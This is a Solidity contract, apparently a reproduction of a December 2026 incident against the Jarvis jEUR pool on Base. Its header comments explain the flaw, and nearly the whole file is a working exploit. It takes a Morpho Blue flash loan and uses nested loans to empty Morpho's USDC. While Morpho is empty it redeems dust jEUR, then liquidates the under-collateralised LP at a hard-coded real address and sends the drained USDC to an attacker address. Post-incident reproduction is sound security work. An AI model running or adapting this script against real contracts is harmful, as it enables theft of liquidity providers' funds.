// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-14 Jarvis incident (Base).
// Same calls as the Foundry suite, with no cheats: the working capital is a
// no-fee Morpho Blue flash loan, so the contract starts empty and the USDC left
// after the loan is repaid is the profit.
//
// The Jarvis jEUR multi-LP pool keeps its USDC collateral in steakUSDC, a
// MetaMorpho vault. Its MorphoModule books the USDC that left the pool on a
// withdraw as deposited + interest - steakUSDC.maxWithdraw(pool). MetaMorpho caps
// maxWithdraw by the USDC that Morpho Blue currently holds, so while a Morpho
// flash loan has emptied Morpho Blue of USDC, a 0.01 jEUR redeem books thousands
// of USDC as "withdrawn": the pool's collateralDeposited and the LPs' collateral
// fall with it. updatePositions then treats the missing USDC as interest and
// splits it between the pool and the DAO commission, leaving the main LP under
// its collateral requirement so it can be liquidated for a profit.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IJarvisPool {
    struct MintParams {
        uint256 minNumTokens;
        uint256 collateralAmount;
        uint256 expiration;
        address recipient;
    }

    struct RedeemParams {
        uint256 numTokens;
        uint256 minCollateral;
        uint256 expiration;
        address recipient;
    }

    function mint(MintParams calldata) external returns (uint256, uint256);
    function redeem(RedeemParams calldata) external returns (uint256, uint256);
    function liquidate(address lp, uint256 numSynthTokens) external returns (uint256);
    function updatePositions() external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant JEUR = IERC20(0x4154550f4Db74Dc38d1FE98e1F3F28ed6daD627d);
    IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IJarvisPool constant POOL = IJarvisPool(0x67aEFc812Ec0A83A327C05d6E7913C35b48BfB94);
    address constant LP = 0x877935876F1b0Ac524d557d31fD4654233Db4524;

    uint256 constant EXPIRATION = type(uint160).max;
    uint256 constant LOAN = 45_142_911_422; // USDC, also the mint amount
    uint256 constant DRAIN_1 = 185_477_237_638_029; // USDC, nested flash loan
    uint256 constant DRAIN_2 = 185_475_535_311_774; // USDC, nested flash loan
    uint256 constant REDEEM_DUST = 0.01 ether; // jEUR
    uint256 constant LIQUIDATE_JEUR = 40_004_033_076_735_117_483_323;
    uint256 constant FINAL_REDEEM_JEUR = 1_968_140_152_546_057_540_013;

    function run() external payable {
        // Working capital is a no-fee Morpho Blue flash loan of exactly the mint amount.
        MORPHO.flashLoan(address(USDC), LOAN, abi.encode(uint8(0)));
        // Whatever USDC is left after the loan is repaid is the drained collateral.
        USDC.transfer(ATTACKER, USDC.balanceOf(address(this)));
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        if (assets == LOAN) {
            // 1. Mint jEUR with the whole loan.
            USDC.approve(address(POOL), LOAN);
            POOL.mint(IJarvisPool.MintParams(0, LOAN, EXPIRATION, address(this)));

            // 2. Twice: drain Morpho Blue's USDC with a nested loan, redeem 0.01 jEUR inside it, update positions.
            MORPHO.flashLoan(address(USDC), DRAIN_1, abi.encode(uint8(1)));
            POOL.updatePositions();
            MORPHO.flashLoan(address(USDC), DRAIN_2, abi.encode(uint8(1)));
            POOL.updatePositions();

            // 3. The main LP is now under its requirement: liquidate it, redeem the rest, repay the loan.
            JEUR.approve(address(POOL), LIQUIDATE_JEUR);
            POOL.liquidate(LP, LIQUIDATE_JEUR);
            JEUR.approve(address(POOL), FINAL_REDEEM_JEUR);
            POOL.redeem(IJarvisPool.RedeemParams(FINAL_REDEEM_JEUR, 0, EXPIRATION, address(this)));
        } else {
            // Morpho Blue is drained: maxWithdraw(pool) is capped, so the dust redeem books most of the deposit as withdrawn.
            JEUR.approve(address(POOL), REDEEM_DUST);
            POOL.redeem(IJarvisPool.RedeemParams(REDEEM_DUST, 0, EXPIRATION, address(this)));
        }
        USDC.approve(address(MORPHO), assets);
    }
}
